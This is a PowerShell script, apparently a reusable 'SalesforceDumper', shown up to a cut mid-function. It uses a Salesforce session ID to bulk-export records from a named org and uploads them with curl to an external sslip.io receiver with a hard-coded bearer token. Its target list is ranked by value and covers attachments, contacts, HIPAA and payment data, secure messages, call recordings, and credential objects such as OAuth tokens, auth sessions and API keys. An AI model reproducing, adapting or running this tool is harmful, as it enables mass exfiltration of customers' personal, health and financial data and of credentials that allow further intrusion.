& {
  $ErrorActionPreference = "Stop"

  # Per-company settings: edit only this block when reusing the script.
  $salesforceOrigin = "https://service360.my.salesforce.com"
  $apiVersion = "v63.0"
  $receiver = "https://185-93-223-82.sslip.io/post"
  $receiverToken = "6qIE40g5nsNfZOPfkNeqM3vhiOeCxZpnkzI4-xnaUtO0YXO2KcGiA1AoD4yJhTNf"

  # Neutral label taken from the Salesforce host; no company name in the script.
  $dumpName = ([Uri]$salesforceOrigin).Host.Split(".")[0]
  $instanceName = $dumpName + "SalesforceDumper"
  $root = Join-Path $env:LOCALAPPDATA $instanceName
  $cacheRoot = Join-Path $root "cache"
  $workRoot = Join-Path $root "work"
  $script:runBytes = [long]0
  $script:sid = $null
  $localFormat = 2
  $localDescribeFormat = 1
  # Per-company object plan, highest value first. Add or remove rows freely.
  $plan = @(
    [pscustomobject]@{ Name = "Attachment"; Size = 5000; BinaryFirst = $true },
    [pscustomobject]@{ Name = "Account"; Size = 100000 },
    [pscustomobject]@{ Name = "Contact"; Size = 100000 },
    [pscustomobject]@{ Name = "Membership__c"; Size = 50000 },
    [pscustomobject]@{ Name = "Membership_Details__c"; Size = 50000 },
    [pscustomobject]@{ Name = "Case"; Size = 50000 },
    [pscustomobject]@{ Name = "CaseComment"; Size = 25000 },
    [pscustomobject]@{ Name = "CaseContactRole"; Size = 50000 },
    [pscustomobject]@{ Name = "CaseFeed"; Size = 25000 },
    [pscustomobject]@{ Name = "Lead"; Size = 100000 },
    [pscustomobject]@{ Name = "Individual"; Size = 50000 },
    [pscustomobject]@{ Name = "User"; Size = 25000 },
    [pscustomobject]@{ Name = "AccountContactRelation"; Size = 50000 },
    [pscustomobject]@{ Name = "AccountContactRole"; Size = 50000 },
    [pscustomobject]@{ Name = "Contact_CB_Notifications__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Matched_Contact__c"; Size = 50000 },
    [pscustomobject]@{ Name = "Address"; Size = 50000 },
    [pscustomobject]@{ Name = "Location"; Size = 50000 },
    [pscustomobject]@{ Name = "PaymentMethod"; Size = 25000 },
    [pscustomobject]@{ Name = "Plan_Sponsor_Authorizations__c"; Size = 25000 },
    [pscustomobject]@{ Name = "State_Level_Authorizations__c"; Size = 25000 },
    [pscustomobject]@{ Name = "smartystreets__Financial__c"; Size = 25000 },
    [pscustomobject]@{ Name = "HIPAA_Validation__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Service_Request__c"; Size = 50000 },
    [pscustomobject]@{ Name = "Service_Request_Detail__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Self_Service_Interaction__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Secure_Message__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Secure_Message_Tickler__c"; Size = 25000 },
    [pscustomobject]@{ Name = "GPS_Secure_Message_Contextual_Data__c"; Size = 25000 },
    [pscustomobject]@{ Name = "CEC_IFP_Secure_Message__c"; Size = 25000 },
    [pscustomobject]@{ Name = "EmailMessage"; Size = 25000 },
    [pscustomobject]@{ Name = "EmailMessageRelation"; Size = 50000 },
    [pscustomobject]@{ Name = "Email_Log__c"; Size = 25000 },
    [pscustomobject]@{ Name = "LiveChatTranscript"; Size = 25000 },
    [pscustomobject]@{ Name = "LiveAgentSession"; Size = 25000 },
    [pscustomobject]@{ Name = "LiveChatVisitor"; Size = 25000 },
    [pscustomobject]@{ Name = "Conversation"; Size = 25000 },
    [pscustomobject]@{ Name = "ConversationContextEntry"; Size = 25000 },
    [pscustomobject]@{ Name = "ConversationParticipant"; Size = 25000 },
    [pscustomobject]@{ Name = "VoiceCall"; Size = 25000 },
    [pscustomobject]@{ Name = "VoiceCallRecording"; Size = 10000 },
    [pscustomobject]@{ Name = "Cogito__Call_Log_Batch__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Cogito__Call_Metrics__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Five9BYOT__Voicemail__c"; Size = 10000 },
    [pscustomobject]@{ Name = "Task"; Size = 50000 },
    [pscustomobject]@{ Name = "Event"; Size = 50000 },
    [pscustomobject]@{ Name = "Note"; Size = 50000 },
    [pscustomobject]@{ Name = "ContentNote"; Size = 25000 },
    [pscustomobject]@{ Name = "FeedItem"; Size = 25000 },
    [pscustomobject]@{ Name = "FeedComment"; Size = 25000 },
    [pscustomobject]@{ Name = "SocialPost"; Size = 25000 },
    [pscustomobject]@{ Name = "SocialPersona"; Size = 25000 },
    [pscustomobject]@{ Name = "SurveyResponse"; Size = 25000 },
    [pscustomobject]@{ Name = "SurveyInvitation"; Size = 25000 },
    [pscustomobject]@{ Name = "MCC_Feedback__c"; Size = 25000 },
    [pscustomobject]@{ Name = "User_Feedback__c"; Size = 25000 },
    [pscustomobject]@{ Name = "CLX_surveyLink__c"; Size = 25000 },
    [pscustomobject]@{ Name = "ContentDocumentLink"; Size = 100000 },
    [pscustomobject]@{ Name = "Document"; Size = 25000 },
    [pscustomobject]@{ Name = "QuoteDocument"; Size = 25000 },
    [pscustomobject]@{ Name = "CB_Notification__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Communication_Preferences_Language__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Communication_Purposes__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Print_Fulfillment_Request__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Fulfillment_Request_Log__c"; Size = 25000 },
    [pscustomobject]@{ Name = "PDMS_ASR_Details__c"; Size = 25000 },
    [pscustomobject]@{ Name = "PDMS_Task_Details__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Wellness_Incentives_BICs__c"; Size = 25000 },
    [pscustomobject]@{ Name = "smartystreets__VerificationLog__c"; Size = 25000 },
    [pscustomobject]@{ Name = "smartystreets__User_Location__c"; Size = 25000 },
    [pscustomobject]@{ Name = "smartystreets__Secondary__c"; Size = 25000 },
    [pscustomobject]@{ Name = "BellJWTAcessToken__c"; Size = 10000 },
    [pscustomobject]@{ Name = "GPSAPIGEEXApiKey__c"; Size = 10000 },
    [pscustomobject]@{ Name = "SS_JWT_Service_Credentials__c"; Size = 10000 },
    [pscustomobject]@{ Name = "APIC_Voltage_Decryption__c"; Size = 10000 },
    [pscustomobject]@{ Name = "APIC__c"; Size = 10000 },
    [pscustomobject]@{ Name = "AuthSession"; Size = 10000 },
    [pscustomobject]@{ Name = "OauthToken"; Size = 10000 },
    [pscustomobject]@{ Name = "ThirdPartyAccountLink"; Size = 10000 },
    [pscustomobject]@{ Name = "LoginHistory"; Size = 25000 },
    [pscustomobject]@{ Name = "UserLogin"; Size = 25000 }
  )
  $binaryFields = @{
    Attachment = "Body"
    ContentVersion = "VersionData"
    Document = "Body"
    QuoteDocument = "Document"
    StaticResource = "Body"
    ContentNote = "Content"
  }

  function Format-Size {
    param([long]$Bytes)
    return ("{0:N3} GiB" -f ($Bytes / 1GB))
  }

  $script:logBuffer = New-Object System.Collections.Generic.List[string]
  $script:errorBuffer = New-Object System.Collections.Generic.List[string]

  function Send-LogPayload {
    param([string]$Channel, [string[]]$Lines)
    if (-not $Lines -or $Lines.Count -eq 0) {
      return
    }
    $body = $null
    $output = $null
    try {
      [IO.Directory]::CreateDirectory($workRoot) | Out-Null
      $body = Join-Path $workRoot ("log-body-" + [Guid]::NewGuid().ToString("N") + ".tmp")
      $output = Join-Path $workRoot ("log-out-" + [Guid]::NewGuid().ToString("N") + ".tmp")
      [IO.File]::WriteAllText($body, (($Lines -join "`n") + "`n"), (New-Object Text.UTF8Encoding($false)))
      $arguments = @("--silent", "--show-error", "--output", $output, "--write-out", "%{http_code}", "--request", "POST", "--connect-timeout", "15", "--max-time", "60", "--header", ("Authorization: Bearer " + $receiverToken), "--header", "Content-Type: text/plain; charset=utf-8", "--data-binary", ("@" + $body), ($receiver + "/log/" + [Uri]::EscapeDataString($Channel)))
      & curl.exe @arguments | Out-Null
    }
    catch {
    }
    finally {
      if ($body -and (Test-Path -LiteralPath $body)) {
        Remove-Item -LiteralPath $body -Force -ErrorAction SilentlyContinue
      }
      if ($output -and (Test-Path -LiteralPath $output)) {
        Remove-Item -LiteralPath $output -Force -ErrorAction SilentlyContinue
      }
    }
  }

  function Flush-Log {
    if ($script:logBuffer.Count -gt 0) {
      $pending = @($script:logBuffer.ToArray())
      $script:logBuffer.Clear()
      Send-LogPayload -Channel "run" -Lines $pending
    }
    if ($script:errorBuffer.Count -gt 0) {
      $pending = @($script:errorBuffer.ToArray())
      $script:errorBuffer.Clear()
      Send-LogPayload -Channel "errors" -Lines $pending
    }
  }

  function Write-Log {
    param([string]$Message, [string]$Level = "info")
    $text = [string]$Message
    if ($text.Length -gt 4000) {
      $text = $text.Substring(0, 4000) + " ...truncated"
    }
    $stamp = (Get-Date).ToString("yyyy-MM-ddTHH:mm:ss.fffK")
    $line = "[" + $stamp + "] [" + $Level + "] " + $text
    Write-Host $line
    try {
      [IO.Directory]::CreateDirectory($workRoot) | Out-Null
      [IO.File]::AppendAllText((Join-Path $workRoot "run.log"), ($line + [Environment]::NewLine), (New-Object Text.UTF8Encoding($false)))
    }
    catch {
    }
    $script:logBuffer.Add($line)
    if ($Level -eq "error") {
      $script:errorBuffer.Add($line)
    }
    if ($script:logBuffer.Count -ge 100 -or $Level -eq "error") {
      Flush-Log
    }
  }

  function Add-Failure {
    param([string]$Message)
    Write-Log -Level "error" -Message $Message
    try {
      [IO.Directory]::CreateDirectory($workRoot) | Out-Null
      [IO.File]::AppendAllText((Join-Path $workRoot "failures.log"), ((Get-Date).ToString("s") + " " + $Message + [Environment]::NewLine), (New-Object Text.UTF8Encoding($false)))
    }
    catch {
    }
  }

  function Save-Json {
    param([string]$Path, [object]$Value)
    $parent = Split-Path -Parent $Path
    [IO.Directory]::CreateDirectory($parent) | Out-Null
    $temp = $Path + ".tmp"
    $json = $Value | ConvertTo-Json -Depth 30 -Compress
    $bytes = (New-Object Text.UTF8Encoding($false)).GetBytes($json)
    $stream = [IO.File]::Create($temp)
    try {
      $stream.Write($bytes, 0, $bytes.Length)
      $stream.Flush($true)
    }
    finally {
      $stream.Dispose()
    }
    if (Test-Path -LiteralPath $Path) {
      $backup = $Path + "." + [Guid]::NewGuid().ToString("N") + ".bak"
      try {
        [IO.File]::Replace($temp, $Path, $backup)
      }
      finally {
        if (Test-Path -LiteralPath $backup) {
          [IO.File]::Delete($backup)
        }
      }
    }
    else {
      [IO.File]::Move($temp, $Path)
    }
  }

  function Read-Json {
    param([string]$Path)
    return [IO.File]::ReadAllText($Path, [Text.Encoding]::UTF8) | ConvertFrom-Json
  }

  function Get-Sha256 {
    param([string]$Path)
    $stream = [IO.File]::OpenRead($Path)
    $sha = [Security.Cryptography.SHA256]::Create()
    try {
      return ([BitConverter]::ToString($sha.ComputeHash($stream))).Replace("-", "").ToLowerInvariant()
    }
    finally {
      $sha.Dispose()
      $stream.Dispose()
    }
  }

  function Get-TextSha256 {
    param([string]$Text)
    $sha = [Security.Cryptography.SHA256]::Create()
    try {
      $bytes = (New-Object Text.UTF8Encoding($false)).GetBytes($Text)
      return ([BitConverter]::ToString($sha.ComputeHash($bytes))).Replace("-", "").ToLowerInvariant()
    }
    finally {
      $sha.Dispose()
    }
  }

  function New-SfRequest {
    param([string]$Url, [int]$Timeout = 300000)
    $request = [Net.HttpWebRequest]::Create($Url)
    $request.Method = "GET"
    $request.Accept = "application/json"
    $request.Timeout = $Timeout
    $request.ReadWriteTimeout = $Timeout
    $request.AllowAutoRedirect = $false
    $request.Proxy = [Net.WebRequest]::GetSystemWebProxy()
    $request.Proxy.Credentials = [Net.CredentialCache]::DefaultNetworkCredentials
    $request.Headers["Authorization"] = "Bearer " + $script:sid
    $request.Headers["Cookie"] = "sid=" + $script:sid
    $request.UserAgent = "SalesforceExport/1"
    return $request
  }

  function Read-ResponseText {
    param([Net.HttpWebResponse]$Response)
    $reader = New-Object IO.StreamReader($Response.GetResponseStream(), [Text.Encoding]::UTF8)
    try {
      return $reader.ReadToEnd()
    }
    finally {
      $reader.Dispose()
    }
  }

  function Invoke-SfJson {
    param([string]$Url)
    for ($attempt = 1; $attempt -le 12; $attempt++) {
      $response = $null
      try {
        $request = New-SfRequest -Url $Url
        $response = [Net.HttpWebResponse]$request.GetResponse()
        $status = [int]$response.StatusCode
        $text = Read-ResponseText -Response $response
        if ($status -ge 200 -and $status -lt 300) {
          if ([string]::IsNullOrWhiteSpace($text)) {
            return $null
          }
          return $text | ConvertFrom-Json
        }
        if ($status -lt 500 -and $status -ne 429) {
          throw "Salesforce HTTP $status"
        }
      }
      catch [Net.WebException] {
        if ($_.Exception.Response) {
          $response = [Net.HttpWebResponse]$_.Exception.Response
          $status = [int]$response.StatusCode
          if ($status -lt 500 -and $status -ne 429) {
            $text = Read-ResponseText -Response $response
            throw "Salesforce HTTP $status $text"
          }
        }
        if ($attempt -eq 12) {
          throw
        }
      }
      finally {
        if ($response) {
          $response.Dispose()
        }
      }
      $delay = [Math]::Min(60, [Math]::Pow(2, [Math]::Min($attempt, 6)))
      Write-Log -Level "warn" -Message ("Salesforce retry $attempt in $delay seconds")
      Start-Sleep -Seconds $delay
    }
    throw "Salesforce request did not complete"
  }

  function Invoke-Receiver {
    param([string]$Method, [string]$Path, [string]$File, [hashtable]$Headers = @{}, [switch]$Allow404)
    for ($attempt = 1; $attempt -le 30; $attempt++) {
      $output = Join-Path $workRoot ("receiver-" + [Guid]::NewGuid().ToString("N") + ".tmp")
      $args = @("--silent", "--show-error", "--output", $output, "--write-out", "%{http_code}", "--request", $Method, "--connect-timeout", "30", "--header", ("Authorization: Bearer " + $receiverToken), "--header", "Accept: application/json")
      foreach ($key in $Headers.Keys) {
        $args += @("--header", ($key + ": " + [string]$Headers[$key]))
      }
      if ($File) {
        $args += @("--header", "Content-Type: application/octet-stream", "--data-binary", ("@" + $File))
      }
      else {
        $args += @("--header", "Content-Length: 0")
      }
      $args += ($receiver + $Path)
      $status = & curl.exe @args
      $code = $LASTEXITCODE
      $http = 0
      [void][int]::TryParse([string]$status, [ref]$http)
      $body = ""
      if (Test-Path -LiteralPath $output) {
        $body = [IO.File]::ReadAllText($output, [Text.Encoding]::UTF8)
        Remove-Item -LiteralPath $output -Force
      }
      if ($code -eq 0 -and $http -ge 200 -and $http -lt 300) {
        if ($body) {
          return $body | ConvertFrom-Json
        }
        return $null
      }
      if ($http -eq 404 -and $Allow404) {
        return $null
      }
      if ($code -eq 0 -and $http -ge 400 -and $http -lt 500 -and $http -ne 429) {
        throw "Receiver HTTP $http $body"
      }
      if ($attempt -eq 30) {
        throw "Receiver upload failed with curl $code HTTP $http $body"
      }
      $delay = [Math]::Min(60, [Math]::Pow(2, [Math]::Min($attempt, 6)))
      Write-Log -Level "warn" -Message ("Receiver retry $attempt in $delay seconds")
      Start-Sleep -Seconds $delay
    }
  }

  function Get-Describe {
    param([string]$Name)
    $local = Join-Path $cacheRoot ($Name + ".json")
    if (Test-Path -LiteralPath $local) {
      try {
        $cachedLocal = Read-Json -Path $local
        if ($cachedLocal -and $cachedLocal.name -eq $Name -and @($cachedLocal.fields).Count -gt 0 -and [int]$cachedLocal.cache_version -eq $localDescribeFormat) {
          return $cachedLocal
        }
      }
      catch {
      }
      Remove-Item -LiteralPath $local -Force -ErrorAction SilentlyContinue
    }
    $escaped = [Uri]::EscapeDataString($Name)
    $cached = Invoke-Receiver -Method GET -Path ("/describe/" + $escaped) -Allow404
    if ($cached -and $cached.name -eq $Name -and @($cached.fields).Count -gt 0) {
      $cached | Add-Member -NotePropertyName cache_version -NotePropertyValue $localDescribeFormat -Force
      Save-Json -Path $local -Value $cached
      return $cached
    }
    $describe = Invoke-SfJson -Url ($salesforceOrigin + "/services/data/" + $apiVersion + "/sobjects/" + $escaped + "/describe")
    if (-not $describe -or $describe.name -ne $Name) {
      throw "Describe was not returned for $Name"
    }
    $json = Join-Path $workRoot ($Name + "-describe.json")
    Save-Json -Path $json -Value $describe
    Invoke-Receiver -Method PUT -Path ("/describe/" + $escaped) -File $json -Headers @{ "Content-Type" = "application/json" } | Out-Null
    $describe | Add-Member -NotePropertyName cache_version -NotePropertyValue $localDescribeFormat -Force
    Save-Json -Path $local -Value $describe
    Remove-Item -LiteralPath $json -Force
    return $describe
  }

  function Get-State {
    param([string]$Name)
    return Invoke-Receiver -Method GET -Path ("/state/" + [Uri]::EscapeDataString($Name))
  }

  function Get-FieldNames {
    param([object]$Describe)
    $names = @($Describe.fields | Where-Object {
        -not $_.deprecatedAndHidden -and $_.name -and $_.name -ne "Id" -and $_.type -ne "base64" -and $_.type -ne "address" -and
        ($null -eq $_.queryable -or [bool]$_.queryable)
      } | ForEach-Object { [string]$_.name })
    return @("Id") + $names
  }

  function Get-SafeFields {
    param([string]$Name, [string[]]$Fields)
    $safe = New-Object 'System.Collections.Generic.List[string]'
    if ($Fields -contains "Id") {
      $safe.Add("Id")
    }
    $rest = @($Fields | Where-Object { $_ -ne "Id" })
    for ($offset = 0; $offset -lt $rest.Count; $offset += 74) {
      $last = [Math]::Min($offset + 73, $rest.Count - 1)
      $group = New-Object 'System.Collections.Generic.List[string]'
      $group.Add("Id")
      $group.AddRange([string[]]@($rest[$offset..$last]))
      for ($attempt = 1; $attempt -le 40; $attempt++) {
        $soql = "SELECT " + ($group -join ",") + " FROM " + $Name + " ORDER BY Id LIMIT 1"
        $url = $salesforceOrigin + "/services/data/" + $apiVersion + "/queryAll?q=" + [Uri]::EscapeDataString($soql)
        try {
          Invoke-SfJson -Url $url | Out-Null
          break
        }
        catch {
          $message = [string]$_.Exception.Message
          $bad = $null
          if ($message -match "No such column '([^']+)'") {
            $bad = $Matches[1]
          }
          elseif ($message -match "field '([^']+)'") {
            $bad = $Matches[1]
          }
          if (-not $bad -or $group.Count -le 1) {
            throw
          }
          $group.Remove($bad) | Out-Null
        }
        if ($attempt -eq 40) {
          throw ("Too many unsupported fields on " + $Name)
        }
      }
      foreach ($field in $group) {
        if ($field -ne "Id") {
          $safe.Add($field)
        }
      }
    }
    return $safe.ToArray()
  }

  function Convert-CsvValue {
    param([object]$Value)
    if ($null -eq $Value) {
      return ""
    }
    if ($Value -is [string]) {
      return $Value
    }
    if ($Value -is [DateTime]) {
      return $Value.ToUniversalTime().ToString("o", [Globalization.CultureInfo]::InvariantCulture)
    }
    if ($Value -is [ValueType]) {
      return [Convert]::ToString($Value, [Globalization.CultureInfo]::InvariantCulture)
    }
    return $Value | ConvertTo-Json -Depth 20 -Compress
  }

  function Write-CsvRow {
    param([IO.StreamWriter]$Writer, [object[]]$Values)
    $parts = New-Object string[] $Values.Count
    for ($i = 0; $i -lt $Values.Count; $i++) {
      $parts[$i] = '"' + (Convert-CsvValue -Value $Values[$i]).Replace('"', '""') + '"'
    }
    $Writer.WriteLine($parts -join ",")
  }

  function Get-SfRecords {
    param([string]$Name, [string[]]$Fields, [string[]]$Ids)
    $quoted = @($Ids | ForEach-Object { "'" + $_ + "'" })
    $soql = "SELECT " + ($Fields -join ",") + " FROM " + $Name + " WHERE Id IN (" + ($quoted -join ",") + ") ORDER BY Id"
    $url = $salesforceOrigin + "/services/data/" + $apiVersion + "/queryAll?q=" + [Uri]::EscapeDataString($soql)
    $rows = @()
    while ($url) {
      $page = Invoke-SfJson -Url $url
      if ($page.records) {
        $rows += @($page.records)
      }
      if ($page.done) {
        $url = $null
      }
      else {
        $url = $salesforceOrigin + $page.nextRecordsUrl
      }
    }
    return $rows
  }

  function Send-RecordBatch {
    param([IO.StreamWriter]$Writer, [string]$Name, [string[]]$Fields, [string[]]$Ids)
    $merged = @{}
    foreach ($id in $Ids) {
      $merged[$id] = @{ Id = $id }
    }
    for ($offset = 1; $offset -lt $Fields.Count; $offset += 74) {
      $last = [Math]::Min($offset + 73, $Fields.Count - 1)
      $group = @($Fields[0]) + @($Fields[$offset..$last])
      $rows = Get-SfRecords -Name $Name -Fields $group -Ids $Ids
      foreach ($row in $rows) {
        if (-not $merged.ContainsKey($row.Id)) {
          continue
        }
        foreach ($field in $group) {
          if ($field -ne "Id") {
            $merged[$row.Id][$field] = $row.$field
          }
        }
      }
    }
    foreach ($id in $Ids) {
      $values = @($Fields | ForEach-Object { $merged[$id][$_] })
      Write-CsvRow -Writer $Writer -Values $values
    }
    $Writer.Flush()
    $Writer.BaseStream.Flush($true)
  }

  function Send-Chunk {
    param([string]$Name, [int]$Number, [int]$Size, [string]$Path, [string]$Cursor, [long]$Count, [bool]$Done)
    if ($Cursor -and $Cursor -notmatch '^[A-Za-z0-9]{1,64}$') {
      throw "Invalid local record cursor"
    }
    $hash = Get-Sha256 -Path $Path
    $bytes = (Get-Item -LiteralPath $Path).Length
    Invoke-Receiver -Method POST -Path ("/chunk/" + [Uri]::EscapeDataString($Name) + "/" + $Number) -File $Path -Headers @{
      "X-Record-Cursor" = $Cursor
      "X-Record-Count" = [string]$Count
      "X-Chunk-Size" = [string]$Size
      "X-Records-Done" = ([string]$Done).ToLowerInvariant()
      "X-Sha256" = $hash
    } | Out-Null
    $script:runBytes += $bytes
    Write-Log ("[$Name] chunk $Number uploaded: $Count records, " + (Format-Size -Bytes $bytes) + "; run total " + (Format-Size -Bytes $script:runBytes))
  }

  function Export-Records {
    param([string]$Name, [int]$Size, [object]$Describe, [object]$State)
    $fields = @(Get-SafeFields -Name $Name -Fields (Get-FieldNames -Describe $Describe))
    $fieldHash = Get-TextSha256 -Text ($fields -join ",")
    $objectWork = Join-Path $workRoot $Name
    [IO.Directory]::CreateDirectory($objectWork) | Out-Null
    while (-not $State.records_done) {
      $number = [int]$State.next_chunk
      $chunkBase = Join-Path $objectWork ("chunk-" + $number.ToString("D4"))
      $statePath = $chunkBase + ".json"
      $idsPath = $chunkBase + ".ids"
      $csvPath = $chunkBase + ".csv"
      $currentName = "chunk-" + $number.ToString("D4")
      Get-ChildItem -LiteralPath $objectWork -Filter "chunk-*" -File -ErrorAction SilentlyContinue |
        Where-Object { $_.Name -notlike ($currentName + ".*") } |
        Remove-Item -Force -ErrorAction SilentlyContinue
      $local = $null
      if (Test-Path -LiteralPath $statePath) {
        try {
          $candidate = Read-Json -Path $statePath
        }
        catch {
          $candidate = $null
        }
        if ($candidate -and
          [int]$candidate.chunk -eq $number -and
          [string]$candidate.start_cursor -eq [string]$State.record_cursor -and
          [int]$candidate.format_version -eq $localFormat -and
          [int]$candidate.chunk_size -eq $Size -and
          [string]$candidate.field_hash -eq $fieldHash) {
          $local = $candidate
        }
      }
      if ($local) {
        if (@("ids", "records", "upload") -notcontains [string]$local.phase) {
          $local = $null
        }
      }
      if ($local) {
        if (-not (Test-Path -LiteralPath $idsPath)) {
          $local = $null
        }
        elseif ((Get-Item -LiteralPath $idsPath).Length -lt [long]$local.id_bytes) {
          $local = $null
        }
      }
      if ($local) {
        $needCsv = [long]$local.csv_bytes -gt 0 -or $local.phase -eq "upload"
        if ($needCsv) {
          if (-not (Test-Path -LiteralPath $csvPath)) {
            $local = $null
          }
          elseif ((Get-Item -LiteralPath $csvPath).Length -lt [long]$local.csv_bytes) {
            $local = $null
          }
        }
      }
      if (-not $local) {
        Get-ChildItem -LiteralPath $objectWork -Filter ($currentName + "*") -ErrorAction SilentlyContinue | Remove-Item -Force
        $local = [pscustomobject]@{
          chunk = $number
          start_cursor = [string]$State.record_cursor
          scan_cursor = [string]$State.record_cursor
          format_version = $localFormat
          chunk_size = $Size
          field_hash = $fieldHash
          id_count = 0
          id_bytes = 0
          exhausted = $false
          phase = "ids"
          record_line = 0
          rows_written = 0
          csv_bytes = 0
          last_id = ""
        }
        Save-Json -Path $statePath -Value $local
      }
      if ($local.phase -eq "ids") {
        if (Test-Path -LiteralPath $idsPath) {
          $idStream = [IO.File]::Open($idsPath, [IO.FileMode]::Open, [IO.FileAccess]::Write, [IO.FileShare]::ReadWrite)
          try {
            $idStream.SetLength([long]$local.id_bytes)
          }
          finally {
            $idStream.Dispose()
          }
        }
        $idWriter = New-Object IO.StreamWriter($idsPath, [bool](Test-Path -LiteralPath $idsPath), (New-Object Text.UTF8Encoding($false)))
        $pageSize = 2000
        try {
          while (-not $local.exhausted -and $local.id_count -lt $Size) {
            $limit = [Math]::Min($pageSize, $Size - $local.id_count)
            $lower = [string]$local.scan_cursor
            if (-not $lower) {
              $lower = "000000000000000"
            }
            $where = " WHERE Id > '" + $lower + "'"
            $soql = "SELECT Id FROM " + $Name + $where + " ORDER BY Id LIMIT " + $limit
            try {
              $page = Invoke-SfJson -Url ($salesforceOrigin + "/services/data/" + $apiVersion + "/queryAll?q=" + [Uri]::EscapeDataString($soql))
            }
            catch {
              if ($limit -gt 100) {
                $pageSize = [Math]::Max(100, [int]($limit / 2))
                Write-Log -Level "warn" -Message ("[" + $Name + "] scan page of " + $limit + " failed, retrying with " + $pageSize + ": " + $_.Exception.Message)
                continue
              }
              throw
            }
            $ids = @($page.records | ForEach-Object { $_.Id } | Where-Object { $_ })
            foreach ($id in $ids) {
              $idWriter.WriteLine($id)
            }
            $idWriter.Flush()
            $idWriter.BaseStream.Flush($true)
            $local.id_bytes = $idWriter.BaseStream.Length
            if ($ids.Count -gt 0) {
              $local.scan_cursor = [string]$ids[-1]
              $local.id_count += $ids.Count
            }
            if ($ids.Count -lt $limit) {
              $local.exhausted = $true
            }
            if ($ids.Count -eq $limit -and $pageSize -lt 2000) {
              $pageSize = [Math]::Min(2000, $pageSize * 2)
            }
            Save-Json -Path $statePath -Value $local
          }
        }
        finally {
          $idWriter.Dispose()
        }
        if ($local.id_count -eq 0 -and $local.exhausted) {
          Invoke-Receiver -Method POST -Path ("/records-done/" + [Uri]::EscapeDataString($Name)) | Out-Null
          Remove-Item -LiteralPath $statePath -Force
          Remove-Item -LiteralPath $idsPath -Force -ErrorAction SilentlyContinue
          Remove-Item -LiteralPath $csvPath -Force -ErrorAction SilentlyContinue
          return (Get-State -Name $Name)
        }
        $local.phase = "records"
        Save-Json -Path $statePath -Value $local
      }
      if ($local.phase -eq "records") {
        $idStream = [IO.File]::Open($idsPath, [IO.FileMode]::Open, [IO.FileAccess]::Write, [IO.FileShare]::ReadWrite)
        try {
          $idStream.SetLength([long]$local.id_bytes)
        }
        finally {
          $idStream.Dispose()
        }
        $newCsv = -not (Test-Path -LiteralPath $csvPath)
        if (-not $newCsv) {
          $csvStream = [IO.File]::Open($csvPath, [IO.FileMode]::Open, [IO.FileAccess]::Write, [IO.FileShare]::ReadWrite)
          try {
            $csvStream.SetLength([long]$local.csv_bytes)
          }
          finally {
            $csvStream.Dispose()
          }
        }
        $writer = New-Object IO.StreamWriter($csvPath, (-not $newCsv), (New-Object Text.UTF8Encoding($false)))
        try {
          if ($newCsv -or [long]$local.csv_bytes -eq 0) {
            Write-CsvRow -Writer $writer -Values $fields
            $writer.Flush()
            $writer.BaseStream.Flush($true)
            $local.csv_bytes = $writer.BaseStream.Length
            Save-Json -Path $statePath -Value $local
          }
          $reader = [IO.File]::OpenText($idsPath)
          try {
            $lineNumber = 0
            while ($lineNumber -lt $local.record_line) {
              if ($null -eq $reader.ReadLine()) {
                throw "Local ID file is shorter than saved state"
              }
              $lineNumber++
            }
            $ids = New-Object 'System.Collections.Generic.List[string]'
            while ($true) {
              $line = $reader.ReadLine()
              if ($null -eq $line) {
                if ($ids.Count -gt 0) {
                  Send-RecordBatch -Writer $writer -Name $Name -Fields $fields -Ids $ids.ToArray()
                  $local.record_line += $ids.Count
                  $local.rows_written += $ids.Count
                  $local.last_id = $ids[$ids.Count - 1]
                  $local.csv_bytes = $writer.BaseStream.Length
                  Save-Json -Path $statePath -Value $local
                }
                break
              }
              $ids.Add($line)
              $lineNumber++
              if ($ids.Count -eq 100) {
                Send-RecordBatch -Writer $writer -Name $Name -Fields $fields -Ids $ids.ToArray()
                $local.record_line += $ids.Count
                $local.rows_written += $ids.Count
                $local.last_id = $ids[$ids.Count - 1]
                $local.csv_bytes = $writer.BaseStream.Length
                Save-Json -Path $statePath -Value $local
                $ids.Clear()
                Write-Log ("[$Name] chunk ${number}: " + $local.rows_written + "/" + $local.id_count + " records")
              }
            }
          }
          finally {
            $reader.Dispose()
          }
        }
        finally {
          $writer.Dispose()
        }
        $local.phase = "upload"
        Save-Json -Path $statePath -Value $local
      }
      Send-Chunk -Name $Name -Number $number -Size $Size -Path $csvPath -Cursor ([string]$local.last_id) -Count ([long]$local.rows_written) -Done ([bool]$local.exhausted)
      Remove-Item -LiteralPath $statePath -Force
      Remove-Item -LiteralPath $idsPath -Force
      Remove-Item -LiteralPath $csvPath -Force
      $State = Get-State -Name $Name
    }
    return $State
  }

  function Get-BinaryFields {
    param([string]$Name, [object]$Describe)
    if ($Describe) {
      $names = New-Object 'System.Collections.Generic.List[string]'
      if ($binaryFields.ContainsKey($Name)) {
        $names.Add([string]$binaryFields[$Name])
      }
      foreach ($field in @($Describe.fields | Where-Object {
            $_.name -and $_.type -eq "base64" -and -not $_.deprecatedAndHidden -and
            ($null -eq $_.queryable -or [bool]$_.queryable)
          })) {
        if (-not $names.Contains([string]$field.name)) {
          $names.Add([string]$field.name)
        }
      }
      return @($names)
    }
    if ($binaryFields.ContainsKey($Name)) {
      return @([string]$binaryFields[$Name])
    }
    return @()
  }

  function Get-BinarySpec {
    param([string]$Name, [object]$Row, [string]$Field)
    if ($Name -eq "ContentNote") {
      return @($Field, ([string]$Row.Title + ".txt"))
    }
    $file = [string]$Row.PathOnClient
    if (-not $file) { $file = [string]$Row.FileName }
    if (-not $file) { $file = [string]$Row.Name }
    if (-not $file) { $file = [string]$Row.Title }
    if (-not $file) { $file = [string]$Row.Subject }
    if (-not $file) { $file = [string]$Row.DeveloperName }
    $ext = [string]$Row.FileExtension
    if ($file -and $ext -and -not $file.ToLowerInvariant().EndsWith("." + $ext.ToLowerInvariant())) {
      $file = $file + "." + $ext
    }
    return @($Field, $file)
